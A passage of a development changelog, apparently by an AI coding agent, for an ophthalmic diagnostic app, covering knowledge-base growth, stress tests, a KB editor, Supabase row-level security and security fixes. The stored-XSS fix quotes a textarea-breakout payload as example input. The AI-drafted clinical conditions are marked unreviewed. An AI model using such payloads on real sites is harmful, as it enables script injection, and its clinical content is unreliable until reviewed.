87% cut); no-con **191 → 163**. Wet-vs-Dry AMD and CRAO-vs-AION separate
correctly; uveitis conditions now score on AC cells/flush/synechiae.

**Verified** — full suite **139/139** (incl. stress + the new health guard);
both e2e browser audits pass (249 conditions, red flags fire, editor correct).
All enriched conditions are **NEEDS_CLINICAL_REVIEW** (AI-modified clinical
content).

**Ongoing:** the remaining domains (glaucoma, lens details, binocular,
refractive, surface) and broader contradicting-token coverage (163 conditions
still have none) are the next enrichment passes — same bounded-rewrite method,
guarded by the health test.

---

## 2026-07-13 — Session 4 (increment W): Stress/fuzz harness + input-surface enrichment + batch 3 (+24 → 249)

**Founder direction:** quality-gated trajectory + "stress test everything."

**What**

- `tests/stress.test.js` (new, 8 heavy checks) — hammers the whole diagnostic
  path and pins the invariants that must never break as the KB grows:
  **3000 random fuzz visits** (never crash, always a bounded/sorted/valid
  differential with scores in [0,1]); **determinism** (same input → same
  output); **red-flag un-suppressibility** — each of the 9 urgent alerts must
  fire buried in heavy random noise (150 iterations each) AND in an
  "everything-on" visit; **KB-wide reachability** (every one of the 249
  conditions can surface — no dead entries anywhere); **adversarial/malformed
  input** (nulls, junk tokens, 500-item arrays, NaN IOP — no crash); **2000
  validator fuzz drafts**; and a **performance** ceiling. Deterministic PRNG so
  any failure reproduces.
- **Input-surface enrichment** (the quality-gated way to add distinct
  conditions): wired 11 new producible tokens — new patient symptoms
  (`recent_eye_trauma`, `chemical_splash`, `high_speed_particle`,
  `jaw_claudication`, `scalp_tenderness`, `oscillopsia`, + a new "Trauma &
  Injury" symptom category) and gave real tokens to fundus signs that produced
  nothing or too little (`optic_pit` was **dead**; `cotton_wool_spots`,
  `cherry_red_spot`, `hyphema_visible` now emit specific signs). Reachable
  tokens 262 → 273.
- `knowledge/expansion.js` — **batch 3 adds 24 conditions** built on those new
  signals so they're genuinely distinct, not near-duplicates: ocular trauma
  (Chemical Eye Burn, Open Globe, Traumatic Hyphema, Intraocular Foreign Body,
  Corneal Laceration, Orbital Blowout, Traumatic Optic Neuropathy, Choroidal
  Rupture, Siderosis, …), systemic/vascular (Malignant Hypertensive
  Retinopathy, Purtscher, **Occult/Systemic Giant Cell Arteritis** — catches
  GCA from jaw claudication + scalp tenderness *before* vision loss), nystagmus
  syndromes, Optic Pit Maculopathy, and immune corneal disease (Mooren, PUK).
  KB now **249 conditions** (curated 137 + expansion 112).

**Verified** — full suite **135/135** incl. the new stress suite; expansion
gate green; both e2e browser audits pass (main app 249 conditions, 0 console
errors; editor still correct). Spot-checks: Chemical Eye Burn tops its
presentation (0.75, urgent); Occult GCA tops its systemic presentation (0.72,
urgent). All red-flag invariants proven un-suppressible under fuzzing.

**Status toward 5x:** 249 = **1.82x**. Batch 3 is all
NEEDS_CLINICAL_REVIEW. The trauma symptom category is now visible in the exam's
symptom picker (renders dynamically).

---

## 2026-07-13 — Session 4 (increment V): Expansion batch 2 (+38 → 225) + differential-noise floor

**What**

- `knowledge/expansion.js` — batch 2 adds **38 more provisional conditions**
  (strabismus/amblyopia, accommodative/vergence, conjunctival & scleral lesions
  incl. neoplasia, lacrimal, more cornea, retinal vascular/dystrophic, neuro
  motility, glaucoma/lens). KB is now **225 conditions** (curated 137 +
  expansion 88). All pass the batch gate.
- **Differential display floor** (`js/engine.js`): the shown differential now
  filters out marginal partial-matches (score < 0.15) BUT always keeps
  safety-gated conditions (e.g. Retinal Detachment on flashes+floaters) and
  never returns empty when there was signal. Without this, a larger KB's
  "shares one symptom" entries (a condition matching only one of its two
  required tokens scores ~0.14) crowded the list and could bury a gated
  red-flag diagnosis. Surfaced by batch 2; fixed generally.

**Why** — these two engine refinements (this floor + increment U's
missing-required penalty) are what let the KB grow without the differential
getting noisier: additions only appear when they genuinely fit.

**Verified** — full suite **127/127**; both e2e browser audits pass (main app:
225 conditions, red flags fire; editor: valid condition scored, contradiction
blocked, near-duplicate warned — and it now correctly BLOCKS re-authoring a
name already in the KB). flashes+floaters differential is clean with Retinal
Detachment still surfaced. All expansion entries remain NEEDS_CLINICAL_REVIEW.

**Status toward 5x:** 225 = 1.64x. The pipeline is proven and each batch is now
smooth; reaching 5x continues the same gated process (and, past a few hundred,
will pair with expanding the exam's input/token surface so conditions stay
distinguishable rather than becoming mutual near-duplicates — flagged for the
next sessions).

---

## 2026-07-13 — Session 4 (increment U): KB expansion infrastructure + provisional batch 1 (+50)

**Founder-authorized** ("expand at least 5x"). This lays the machine for
volume and lands the first validated batch.

**What**

- `knowledge/expansion.js` (new) — a segregated, clearly-provisional batch of
  **50 AI-drafted conditions** across retina, uveitis, cornea, glaucoma,
  neuro-ophthalmology, lens, oculoplastics and strabismus (e.g. Diabetic
  Macular Edema, Proliferative Diabetic Retinopathy, Giant Cell Arteritis,
  Idiopathic Intracranial Hypertension, Acanthamoeba/Fungal Keratitis, corneal
  dystrophies, Ocular Myasthenia, Adie pupil, Sympathetic Ophthalmia, …). Kept
  in its own file so the curated 137 stay pristine and the batch is easy to
  audit or remove. Folded into the KB by the loader. KB is now **187
  conditions**.
- `tests/kb-expansion.test.js` (new, 6 checks) — the **gate every future batch
  must pass**: zero lint errors (via the shared authoring compiler), every
  required token reachable (no dead entries), no name collisions with the
  curated set, the REAL engine surfaces each entry from its own evidence, and
  red flags still fire.
- **Scoring refinement** (`js/engine.js`): missing **required** tokens now
  penalize multiplicatively (`req_missing_factor` 0.45 per absent hallmark).
  "Required" now means required — a two-hallmark condition with only one token
  present no longer floats up (this is what kept new urgent entries like
  Phacomorphic Angle Closure from perturbing the POAG/AACC differentials).
  Every golden vignette stayed green.

**Design rules the batch obeys** (enforced by the gate): required tokens are
drawn only from the 262 already-reachable tokens (so each condition can
actually fire with no new input wiring), and a generic hallmark (e.g.
`high_iop`) is always paired with a distinguishing token (e.g.
`steroid_history`) so additions don't pollute unrelated differentials. ICD
codes are intentionally deferred to the founder's review step (whole batch is
NEEDS_CLINICAL_REVIEW).

**Verified** — full suite **127/127**; the expansion gate passes; main-app
headless audit passes (187 conditions, 0 console errors, all red flags fire).
Clinically sanity-checked: diabetic + floaters → Proliferative Diabetic
Retinopathy tops (0.72, urgent); elderly sudden vision loss → Giant Cell
Arteritis surfaces alongside AION; POAG and AACC rank correctly.

**NEEDS_CLINICAL_REVIEW** — all 50 are provisional textbook drafts; the founder
verifies tokens/urgency/ICD (via the editor). **This is 1.36x; reaching 5x is
an ongoing, gated process** — each further batch is drafted the same way and
must pass the same gate. Frozen-count guard changed to protect the *curated*
137 from silent drops while letting the expansion grow.

---

## 2026-07-13 — Session 4 (increment T): No-code KB Editor + owner-only cloud write path

**Founder-authorized.** He asked for a UI to author the knowledge base without
coding — fill fields, they become working engine conditions — with live
warnings for duplicates, contradictions, and illogical/dead entries; saving to
an owner-only cloud path. Decisions he made this session: *editor first, then a
big provisional seed*; *owner-only cloud write with one-click publish*.

**What**

- `js/kb-authoring.js` (new) — the KB **compiler + linter**, pure and
  unit-tested, shared by the editor AND the (coming) bulk seeder so they can
  never disagree. Turns filled fields → the engine's native condition object
  (the field *is* the code — no lossy codegen step). Lints for: duplicate
  name (error), **near-duplicate** (similar name *and/or* high req+sup token
  overlap → warn), **contradictions** (same token in req&con or sup&con →
  error), acute+chronic clash, urgent-without-hallmark, self/dead exclusions,
  and the founder's headline ask — **"this can never fire"**: a required token
  nothing in the exam produces is flagged loudly (reuses the token registry's
  reachability). Errors block a clean save; warnings are advisory.
- `js/ui-kb-editor.js` + `pgKbEditor` page + editor CSS — the owner-facing
  form: name/domain/route, token pickers with autocomplete from the existing
  vocabulary (so you reuse tokens instead of minting near-duplicates), urgent
  toggle, exclusions, ICD. A **live checks panel** runs the linter as you type,
  plus a preview of the exact stored object. "Save to my KB" applies to the
  running engine immediately (offline) and upserts to the cloud when you're the
  owner; "Publish to all devices" snapshots the whole KB as a new version
  through the remote-update pipeline (increment R).
- `js/kb-remote.js` — local-authoring support: authored conditions are applied
  in place, persisted to a local-edits cache, and **re-applied after any
  remote bundle load** so not-yet-published edits are never dropped;
  `kbExportCurrentBundle()` for publishing.
- **Owner-only cloud write path** (Supabase): a `kb_editors` allowlist, a
  `private.is_kb_editor()` SECURITY DEFINER check (mirrors the existing
  `private.is_clinic_*` helpers, kept off the API surface), and editor-only
  INSERT/UPDATE policies on `kb_conditions`/`kb_versions`. Public stays
  read-only; no client DELETE. The editor entry point appears only for the
  owner.

**Why** — the founder is the clinical authority and a non-engineer; he must be
able to grow/correct the KB continuously without touching code, and be warned
before shipping something contradictory or dead. This is also the safe engine
for reaching 5x volume: everything authored is flagged NEEDS_CLINICAL_REVIEW,
red-flag alerts stay in engine code (no bundle can disable them), and writes
are RLS-gated to the owner.

**Verified**
- `tests/kb-authoring.test.js` (14 tests): every lint rule, incl. duplicate,
  near-duplicate, req/con contradiction, unreachable ("can never fire")
  required token, dead/self exclusion, edit-self-not-duplicate.
- **Owner-write RLS proven server-side** by JWT impersonation: a non-editor is
  BLOCKED from inserting (0 rows); the editor can upsert a condition and
  publish a version (incl. the ON CONFLICT re-publish path, which needed an
  editor read policy so drafts are visible). Security advisors: clean.
- **Editor driven in a real browser** (headless Chromium): owner sees the
  button; a valid condition validates, saves, and is **immediately scored by
  the engine**; it persists to the local-edits cache; a req/con contradiction
  is blocked (save disabled); a near-duplicate of the richer real MGD entry is
  warned (not blocked); red flags still fire. Full suite 121/121; main-app
  audit still passes (137 conds, 0 console errors).

**Setup the founder needs to do once** (documented in CLOUD_SETUP.md): sign in
to his cloud account, then be added to `kb_editors` (one SQL line / I can do it
via MCP once he gives his auth email). Until then he can author locally with
the `entopic_kb_editor_local` override; cloud publish needs the allowlist.

**Next (increment U):** the 5x provisional content seed — drafted through this
same validated pipeline, real ICD codes, all review-flagged.

---

## 2026-07-12 — Session 3 (increment S): Knowledge-base expansion (+7 conditions, +tokens, dead-ends resolved)

**Founder-authorized** (asked to expand the KB, tokens, and scoring).

**What** — added 7 clinically important conditions the KB was missing, all
across three domains, each with a reachability test proving a plausible
presentation surfaces it:
- **Orbital Cellulitis** (urgent) — and this **resolves the NEEDS_REVIEW
  dead-end**: Preseptal Cellulitis's exclusion used to point at a
  non-existent `orbital_cellulitis` (could never fire, and was inverted).
  Now orbital exists, is urgent (so it can never be suppressed), carries the
  correct-direction `orbital → excludes → preseptal`, and preseptal
  `con`-tags proptosis/restricted_motility so orbital signs lower its score.
- **Endophthalmitis** (urgent), **Scleritis** (urgent) + **Episcleritis**
  (benign) with a scleritis→episcleritis exclusion, **Thyroid Eye Disease**,
  **Horner Syndrome** (urgent) with a `con: diplopia` discriminator vs CN III
  palsy, **Migraine with Visual Aura**.
- New presenting tokens wired end-to-end (UI symptom list → tokenizer →
  KB): `proptosis`, `lid_retraction`, `anisocoria`, `deep_boring_pain`,
  `pain_worse_night`, `sectoral_redness`, `scintillating_scotoma`. New
  tokenizer producers: autoimmune history → `autoimmune_history`; pupil
  size diff → `anisocoria`; a new optional orbit/exophthalmometry field set
  → `proptosis`/`lid_retraction`.
- All 7 ICD-10 codes looked up and verified real + billable (FY2026) via the
  ICD tool; each flagged `NEEDS_CLINICAL_REVIEW` like the rest of the map.

KB is now **137 conditions / 21 urgent / 9 domains** (was 130 / 17). Frozen
count guard and KB file headers updated.

**Why** — these are common/urgent entities a real ophthalmic tool must not
miss (orbital cellulitis, endophthalmitis, scleritis, TED). The new scoring
(increment Q) plus objective-test tokens make the additions rank sensibly.

**Verified** — new suite `tests/engine-new-conditions.test.js` (9 tests): each
condition surfaces from a plausible presentation; orbital outranks preseptal
when orbital signs present and is never suppressed; scleritis outranks
episcleritis; Horner's score drops when diplopia (CN III sign) is present;
red flags unchanged. Full suite 107/107; e2e browser audit passes (137
conditions, 0 console errors, all three red flags fire).

**NEEDS_CLINICAL_REVIEW** — the 7 new entries are AI-authored textbook feature
sets. Founder to verify tokens, urgency flags, and the two new exclusions
before trusting their rankings (flagged inline in each KB file and in
NEEDS_REVIEW).

---

## 2026-07-12 — Session 3 (increment R): Remotely-updatable knowledge base

**Founder-authorized** (asked for the KB to be remotely updatable "as many
times as possible" for expansion/correction/re-wiring).

**What** — `js/kb-remote.js` (new) lets the build owner publish KB updates to
the cloud and have every installation pick them up with no app rebuild:
- **Publish** (owner only): `node tools/seed-cloud-kb.js --version X.Y.Z` →
  apply the SQL (writes `kb_versions`, a published, world-readable bundle).
  There is **no client write path** to the KB tables — RLS is read-only.
- **Consume**: at boot the app applies the newest **cached** bundle (works
  fully offline), then checks the cloud in the background and every 12 h.
  A newer valid bundle is downloaded, cached, and applied; the KB globals
  are swapped **in place** and every index rebuilt (increment P made this
  safe), so the running engine picks it up.
- **Safety rails** (all fail-closed): a bundle is rejected unless it is
  structurally valid, has ≥100 conditions, has no duplicate names, and
  **retains every urgent condition the shipped app knows** (protects
  sight-threatening entries from accidental deletion — they can still be
  edited). A bundle downloaded while an exam is open is **deferred** to the
  next boot so the differential never shifts mid-exam. Red-flag alerts and
  the advisory-only framing live in **code, not the KB**, so no bundle can
  disable them.
- Dashboard KB-info modal shows the live version/source/count and a "Check
  for updates" button; a pending deferred update is surfaced.

**Why** — the founder is the clinical authority and will correct/expand the
KB continuously; he must be able to ship those changes to all users without
an engineer in the loop, and without ever weakening offline-first or safety.

**Verified** — `tests/kb-remote.test.js` (9 tests): validator accepts the real
KB, fails closed on malformed/gutted/urgent-dropping/duplicate bundles;
version compare + apply/defer/skip decision matrix; in-place swap rebuilds
indexes and the REAL engine runs on the updated KB; red flags survive an
update; ICD backfill applies; and a **publish/consume contract test** proves
the bundle `tools/seed-cloud-kb.js` emits is exactly what `js/kb-remote.js`
accepts (guards against the two tools drifting apart). Cloud `kb_versions`
RLS re-confirmed read-only with no client write path.

**Not verifiable from this sandbox** — the live in-app HTTP fetch from
`kb_versions` (egress to the project domain is blocked here). The founder
runs the one-command publish on a normal network; the fetch/validate/apply
logic it feeds is unit-tested above. Documented in CLOUD_SETUP.md.

---

## 2026-07-12 — Session 3 (increment Q): Scoring rework — matched-evidence scoring + objective-test confirmation

**Founder-authorized** (this was the NEEDS_REVIEW "sparse-definition score
inflation" item, deliberately parked until his go-ahead; he asked for exactly
this rework).

**What**

- `js/engine.js` `scoreCondition` — replaced normalize-by-own-maximum with a
  structural mix: required-criteria fraction (60%) + saturating credit for
  *matched* supportive evidence (25%) + saturating credit for *matched*
  objective tests (15%). A condition's score now depends only on what
  MATCHED — never on how many tokens its definition happens to list, which
  was the mechanism that let leaner definitions outscore richer ones on
  identical evidence. Contradictions are now multiplicative per-match
  (×0.55 each; two contradictions hurt far more than one). Temporal
  fit/mismatch is a small multiplier (×1.08 / ×0.85). Conditions with no
  required tokens cap at ~0.70 on sup/test evidence alone. Hard rules kept:
  all-required-missing → 0; sparse encounters halved; red-flag alerts remain
  a separate, unconditional stage.
- `js/engine.js` tokenizer — measured TBUT now emits `TBUT_reduced` +
  `tear_film_instability` (and Schirmer emits `schirmer_low`) alongside the
  symptom-domain tokens, so objective results are scored as CONFIRMATION
  instead of a no-op re-add of what the patient already said. This is the
  "accuracy improves as the exam proceeds" mechanism: `tests` tokens in the
  KB were previously never produced and never scored.
- `generateEvidence` — matched tests count as matched evidence in the glass
  box; the suggested-tests list now shows only tests NOT yet done (shrinks
  as the workup proceeds). Flow map shows a `tests:` count.

**Why** — the old method's rankings were provably distorted by definition
richness; the founder asked for scoring accuracy work and hugely expandable
KB (where inconsistent definition richness across thousands of entries would
have amplified the distortion). All constants are documented as structural
engineering values, not claimed clinical statistics; calibration against
real data remains future work (the registry flywheel).

**Verified** — before/after panel of 7 vignettes: the documented inflation
case now ranks Dry Eye (MGD) 0.89 > Aqueous 0.74 > Exposure Keratopathy 0.68
(was: Exposure Keratopathy first); AACC still tops its presentation at 1.00;
Retinal Tear still tops flashes+floaters; non-specific "Conjunctival
Hyperemia" no longer ties specific diagnoses. ALL golden clinical vignettes
passed UNCHANGED (no expectation edits needed); 89/89 tests green after
registry regeneration (TBUT_reduced/schirmer_low/tear_film_instability now
have producers).

---

## 2026-07-12 — Session 3 (increment P): Full-build critical audit — 4 real bugs found and fixed

A deliberate verification pass over every module (engine, KB loader, storage,
mirror, cloud sync, UI renderers, LLM wrapper) plus an end-to-end headless-
browser audit of the whole app. Four genuine defects found; all fixed, all
pinned by new tests.

**1. Flow map crash (stack overflow) — `js/engine.js`**
The scale optimization (increment K) left a broken fallback in
`scoreCondition`/`generateEvidence`: when called *without* a shared token Set,
the membership helper recursed into itself infinitely. The glass-box flow
map's exclusion layer calls exactly that shape — opening it crashed with a
RangeError. Fallback now does the intended linear scan. New test
(`tests/engine-noset.test.js`) pins both call shapes to identical results
across the whole KB.

**2. Flow map could misreport urgent conditions as excluded — `js/ui-flowmap.js`**
The exclusion layer re-runs scoring for display but dropped the `urgent` flag,
so the engine's "urgent conditions are never suppressed" protection didn't
apply to the *display* — the map could show an urgent condition struck
through as excluded when the engine actually kept it. The re-run now carries
`urgent`, matching the real pass. (Display-only; the actual differential and
alerts were never affected.)

**3. Multi-device data-loss race in cloud sync — `js/cloud-sync.js` + `js/storage.js` + `js/app.js`**
`cloudDrain` stamped **every** patient with "now" on **every** push, so any
save on device A made all A's records look newest; device B's LWW merge would
then overwrite B's own not-yet-pushed edits with stale data — silent data
loss. Now: patients/visits carry a per-record `updated` stamp (set at
creation and, in `doSave`, only when the record actually changed), and drain
pushes each record's own stamp — never "now". Stampless legacy records push
the epoch so they can never claim to be newest. Pinned by new drain and
doSave stamping tests (`tests/cloud-sync.test.js`, `tests/storage-stamp.test.js`).

**4. Stale clinical exclusion rules after runtime KB growth — `knowledge/loader.js`**
`KB_EXCLUSION_MAP` (used by the engine's exclusion stage), `KB_ROUTES`, and
`KB_TOKEN_STATS` were built once at load and NOT refreshed by
`rebuildKbIndexes()` — a cloud-loaded/grown KB would run with outdated
exclusion rules. All derived registries now rebuild together. (The first
attempt exposed a var-hoisting wipe — initializers running after the build
erased it — so the initial build call now lives at the end of the file, with
a comment explaining why. Verified: growth + rebuild refreshes everything.)

**Also in this pass**
- `js/claude.js` — the interpretive-remarks prompt sent the **patient's full
  name** to the LLM API, violating the PII guardrail. The summary is now
  de-identified (age + sex only). Pinned by `tests/llm-privacy.test.js`.
- `index.html` — removed the prefilled default password ("12345") from the
  account-setup form.

**Verified:** 89/89 unit tests pass. End-to-end headless-Chromium audit of the
real app: boots with zero console errors; signup → login → new patient →
urgent presentation (flashes+floaters+sudden vision loss, IOP 45) → all three
red-flag alerts fire, differential ranks Retinal Tear (urgent) first; flow map
+ exclusion layer render without crashing; XSS payload stays inert;
persistence round-trips across reload with the new per-record stamps. Supabase
security advisors: clean (0 findings).

**Known limitations documented (not silently fixed):** LWW compares timestamp
strings lexically (server `+00:00` vs local `Z` formats can misorder within
the same millisecond — negligible in practice); the server upsert itself is
last-push-wins (client-side LWW mitigates; a server-side guard is future
work); the Realtime socket doesn't refresh its JWT mid-connection (after
token expiry the 12 s polling fallback covers liveness). Local app login
remains a device-local convenience gate (plaintext in localStorage) — see
NEEDS_REVIEW.

---

## 2026-07-11 — Session 3 (increment O): Update Claude API model to current release

**What**

- `js/claude.js` — the interpretive-remarks call now uses the current Sonnet
  model (`claude-sonnet-5`) instead of `claude-sonnet-4-20250514`, which is a
  deprecated/dated identifier and would eventually stop being served.

**Why**

The Claude API path is downstream-only (interpretive remarks + speech parsing;
never diagnosis — that stays deterministic in the engine offline), and it is
optional and spend-sensitive for the founder. A like-for-like move to the
current Sonnet line keeps that lightweight, low-cost behaviour while removing a
stale, soon-to-break model string. No request shape, headers, or firewall
around the LLM changed — the engine still runs fully without the API.

**Verified:** No behavioural change to test — the request body only swaps the
model string; the existing suite still passes (no code path depends on the
model ID). The offline diagnostic path is untouched.

---

## 2026-07-05 — Session 3 (increment N): Fix stored-XSS in free-text fields

**What**

- `js/app.js` — `esc()` now fully HTML-escapes (`&`, `<`, `>`, `"`) instead of
  escaping quotes only. It is used at 115 render sites, including **16 clinical
  free-text `<textarea>` bodies** (chief complaint, history, medications,
  allergies, every "notes" field, the plan). A quotes-only escape let input
  like `</textarea><img src=x onerror=…>` break out of the textarea and execute
  — a stored-XSS hole.
- `tests/escaping.test.js` (5 tests) pins full-escaping, correct `&`-first
  ordering, and null/number handling.

**Why**

Real vulnerability, and its blast radius just grew: with cloud sync, another
clinician's free text (or a pasted patient complaint) now renders on your
screen, so unescaped markup is executable stored XSS across a clinic. Full
escaping is safe in both attribute and element-body contexts (these are always
raw user strings), so upgrading the one helper closes every site at once.

**Verified:** 83/83 unit tests pass. Headless-Chromium test: a malicious chief
complaint / medication / plan payload is entity-encoded in the rendered
textareas — the injected `onerror`/`<script>` handlers do **not** fire and no
`</textarea>` breakout survives.

---

## 2026-07-05 — Session 3 (increment M): Backend security hardening (RLS helpers, advisor clean)

**What**

- Moved the three `SECURITY DEFINER` RLS helper functions
  (`is_clinic_member`, `is_clinic_admin`, `clinic_member_count`) out of the
  API-exposed `public` schema into a `private` schema, so PostgREST no longer
  exposes them as `/rest/v1/rpc/*` endpoints. Granted `EXECUTE` back to
  `authenticated` (RLS policy evaluation requires it) and `USAGE` on the
  `private` schema; revoked from `anon`/`public`.
- Verified RLS still enforces correctly after the move, and the 6
  security-definer advisor warnings are now cleared.

**Why**

The Supabase security advisor flagged the helpers as publicly callable via RPC
(a minor information-disclosure surface). The `private`-schema pattern is
Supabase's recommended fix and removes the exposure without weakening RLS.

**Verified (looping):** re-ran the tenant-isolation proof with a fresh user
after the change — the signed-in user saw exactly their own clinic's patients
(RLS evaluates the moved helpers correctly). Advisor re-run: the 6 warnings are
gone; only a low-priority Auth toggle (leaked-password protection) remains,
noted in NEEDS_REVIEW. Test fixtures cleaned up; KB sample intact.

---

## 2026-07-05 — Session 3 (increment L): Supabase backend — multi-tenant sync, auth, live dashboard, cloud KB

**What**

- **Supabase project `entopic`** created (free tier, $0/mo, confirmed before
  proceeding). Schema via migrations: `clinics`, `clinic_members` (roles),
  `patients`, `visits`, de-identified `encounters`, and `kb_conditions` /
  `kb_versions` (the KB authoring/growth platform). **RLS on every table**;
  Realtime enabled on patients/visits with `REPLICA IDENTITY FULL` so change
  events are RLS-filtered per clinic. Security-definer helpers revoked from
  `anon` (advisor clean).
- **Client** (`js/cloud-config.js`, `js/cloud-sync.js`) — plain fetch +
  WebSocket, no SDK/CDN. Email/password auth, clinic create/join, an
  offline-first outbox (push patients/visits when online), pull + Realtime
  merge (last-writer-wins), token refresh, polling fallback, status surface.
  Wired into `storage.js` (one guarded line, like the IndexedDB mirror) and a
  new dashboard **"Cloud Sync & Multi-User"** card (`js/app.js`).
- `tools/seed-cloud-kb.js` — generates idempotent upsert SQL to push the full
  local KB (and a published `kb_versions` bundle) into the cloud.
- `docs/CLOUD_SETUP.md` — what's built, the verification table, and the manual
  two-browser live-sync runbook.
- `tests/cloud-sync.test.js` (9 tests): LWW merge, open-exam-visit protection,
  no echo loop, enqueue/gating, disabled-dormant, status states.

**Why**

The founder greenlit the full arc: multi-user, live dashboard updates, and a
KB built to grow 100x. This delivers the backend foundation while keeping the
offline-first exam untouched.

**Verified**

- **Tenant isolation proven server-side** by impersonating two users in two
  clinics via JWT claims: Dr A saw only Clinic A's patient, Dr B only Clinic
  B's, and Dr A's cross-tenant **insert was blocked** (0 intruder rows).
- Realtime publication + replica identity confirmed; KB round-trip proven
  (sample seeded, incl. a VERIFIED review-status row).
- 78/78 unit tests pass; browser smoke + cloud-card render clean; app fully
  functional offline (signed-out card, nothing queued).

**Honest limitation:** the live browser↔Supabase WebSocket round-trip could
not be exercised from this build sandbox (its egress proxy blocks the project
domain). It is covered by the `docs/CLOUD_SETUP.md` runbook — run once on a
normal network. The security-critical half (RLS isolation) IS proven here.

**Guardrails:** no server-side diagnosis; PII/registry separated; engine never
a network dependency; free tier only.

---

## 2026-07-05 — Session 3 (increment K): Engine indexed for 100x knowledge-base scale

**What**

- `knowledge/loader.js` — precomputed KB indexes rebuilt by
  `rebuildKbIndexes()` (so a cloud-grown KB can refresh them):
  `KB_ROUTE_INDEX` (route→conditions), `KB_REQ_TOKEN_INDEX` (any required
  token→conditions), `KB_REQ_FIRST_INDEX`, `KB_NAME_INDEX` (O(1)
  `findCondition`), `KB_NOREQ_CONDS`.
- `js/engine.js` — the two hot paths no longer scan the whole KB every run:
  - **Scoring** now iterates only conditions that require a *present* token
    (via `KB_REQ_TOKEN_INDEX`) and sit on an active route. Since the engine
    already forces score 0 unless a required token matched, this yields
    *identical* results — but cost scales with the evidence, not the KB.
  - **Data-driven route activation** uses `KB_REQ_FIRST_INDEX` instead of a
    full scan.
  - `scoreCondition` / `generateEvidence` take a shared token `Set` for O(1)
    membership instead of `Array.indexOf`.
  - A deterministic tie-break by `_index` makes ordering independent of
    iteration/indexing. Full-scan fallbacks retained if indexes are absent.
- `tests/engine-scale.test.js` (3 tests): results **identical** at 1x vs 100x
  (13k conditions), red-flags still fire inside a 100x KB, and a perf ceiling
  (100x run < 40 ms) to prevent regressions.

**Why**

The founder wants the KB to grow ~100x. Measured before: a 13,000-condition
KB took **~144 ms per keystroke** — unusable. The engine ran O(N) scans on
every data change.

**Verified (looping benchmark):** realistic large-KB benchmark (distinct
conditions, so a given encounter matches a small slice):

| KB size | before | after |
|---|---|---|
| 130 (1x) | 0.77 ms | 0.32 ms |
| 13,000 (100x) | 143.8 ms | **3.97 ms** (~37x faster) |
| 65,000 (500x) | — | 26 ms |
| 130,000 (1000x) | — | 56 ms |

Top diagnosis and problem foci identical across all sizes. 70/70 tests pass;
browser smoke clean; token registry in sync.

---

## 2026-07-05 — Session 3 (increment J): IndexedDB safety mirror — clinic data survives a wiped browser store

**What**

- `js/storage-mirror.js` (new) — every clinic-data write (users, patients,
  visits, settings, registry queue) is now also mirrored into **IndexedDB**
  (hundreds of MB, a different browser-eviction class than localStorage).
  At boot, if localStorage is found empty while the mirror has data, the app
  **restores everything automatically and reloads once** (session-flag
  loop guard). Mirror writes are async fire-and-forget — they can never
  block or fail a save. The API key is deliberately not mirrored.
- `js/storage.js` — two guarded hook lines in `saveStore`/`removeStore`
  (works unchanged if the mirror script is absent). localStorage remains the
  primary store; no API or behavior change on the happy path.
- `index.html` — one script tag (mirror loads before storage.js).
- `tests/storage-mirror.test.js` (4 tests): pure recovery-decision logic
  (never fires with local data present / on fresh installs / twice per
  session), safe no-op loading without a browser, hook wiring, script order.

**Why**

The founder confirmed everything stays stored locally — so local storage
must stop being a single point of failure. Today "clear browsing data"
destroys the entire clinic. This is the biggest data-loss risk in the app,
fixed additively, fully offline, with zero UI or workflow change. It also
de-risks the future full IndexedDB migration (Phase 4) and any later cloud
backup: both now have a local redundancy layer beneath them.

**Verified:** 67/67 unit tests pass; browser smoke clean; and a full
end-to-end disaster drill in headless Chromium — seed data through the real
save path → confirm mirror contents → wipe localStorage completely → reload
→ **all patients/visits/users restored automatically**, second reload does
not loop.

---

## 2026-07-05 — Session 3: Supabase integration exploration (ideas document, no build)

**What**

- `docs/SUPABASE_EXPLORATION.md` — a founder-requested exploration of what a
  Supabase backend could provide *around* the local-first app: automatic
  backup via an outbox sync, real auth + clinic/roles/RLS multi-tenancy,
  multi-device clinic flow (technician pre-testing → doctor's lane via
  Realtime), PII/clinical separation at the database, the anonymized-registry
  → calibration/validation flywheel, signed KB-version distribution with a
  founder review page, an Edge-Function LLM proxy (moves the API key
  server-side and *enforces* de-identification), Storage for
  drawings/OCT/fundus images, clinic analytics, and (much later)
  patient-facing intake. Includes a "what Supabase must NEVER become"
  section (no diagnostic-path dependency, no PII/analytics mixing, no
  server-side scoring) and a sequenced, independently-shippable roadmap
  with cost notes (steps 0–5 fit the free tier).

**Why**

The founder confirmed everything stays stored locally but asked for the full
range of ideas a Supabase integration could provide. This records the
exploration durably so the eventual go/no-go is an informed decision.

**Deliberately NOT done (guardrail):** no Supabase org/project created, no
tier chosen, no spend, no architecture committed. Awaiting the founder's
call on the recommended first arc (IndexedDB → Auth/RLS → outbox sync).

---

## 2026-07-04 — Session 2 (increment I): ICD-10 coverage completed — all 130 conditions

**What**

- `knowledge/icd-map.js` — expanded from 23 to **all 130 conditions coded**
  (100% ICD-10-CM coverage; was 0/130 at session start). Every code was
  looked up AND validated as real + billable against ICD-10-CM 2026 via the
  connected tool — none invented. Defaults use the "unspecified eye/stage"
  variant; every entry is `NEEDS_CLINICAL_REVIEW` with provenance, official
  label, and a `caution` note wherever the mapping is a judgment call
  (no dedicated code, an assumption like diabetes type, or a forced
  laterality for combination codes such as CRVO/BRVO/CME).
- `tests/icd-map.test.js` — added a guard that **every** condition carries a
  code (not just urgent ones), so coverage can't silently regress.
- `NEEDS_REVIEW.md` — updated the ICD section with the full list of
  judgment-call mappings for the founder (Diabetic Retinopathy type/ME
  assumption highlighted as most important to confirm).

**Why**

Finishing gap 3. The coding page is now fully populated for every possible
differential, while keeping the "provisional / verify / advisory only"
framing intact (the ⚠ verify flags and disclaimer from increment E apply to
all of them).

**Verified:** 63/63 tests pass; audit shows 130/130 coded (100%); browser
smoke clean. A handful of codes (ERM, CME, macular edema, MacTel,
quadrantanopia, diabetic retinopathy) were explicitly re-validated against the
tool before commit to keep the "verified" provenance honest.

---

## 2026-07-04 — Session 2 (increment H): Data-driven routing — fixes 50 silently-undiagnosable conditions

**What**

- `js/engine.js` — `selectRoutes` now has a general **data-driven pass**: if
  ALL of a condition's required tokens are present, its route is activated so
  the condition can be scored. The hardcoded symptom triggers remain as a
  fast path.
- `tests/engine-reachability.test.js` — permanent guard: **every** condition
  must be self-reachable (appear in the differential when all its own
  evidence is present).

**Why — this was the biggest correctness gap found this session.**

A mechanical probe (inject each condition's own req+sup tokens, check it
surfaces) found **50 of 130 conditions were silently un-diagnosable**: their
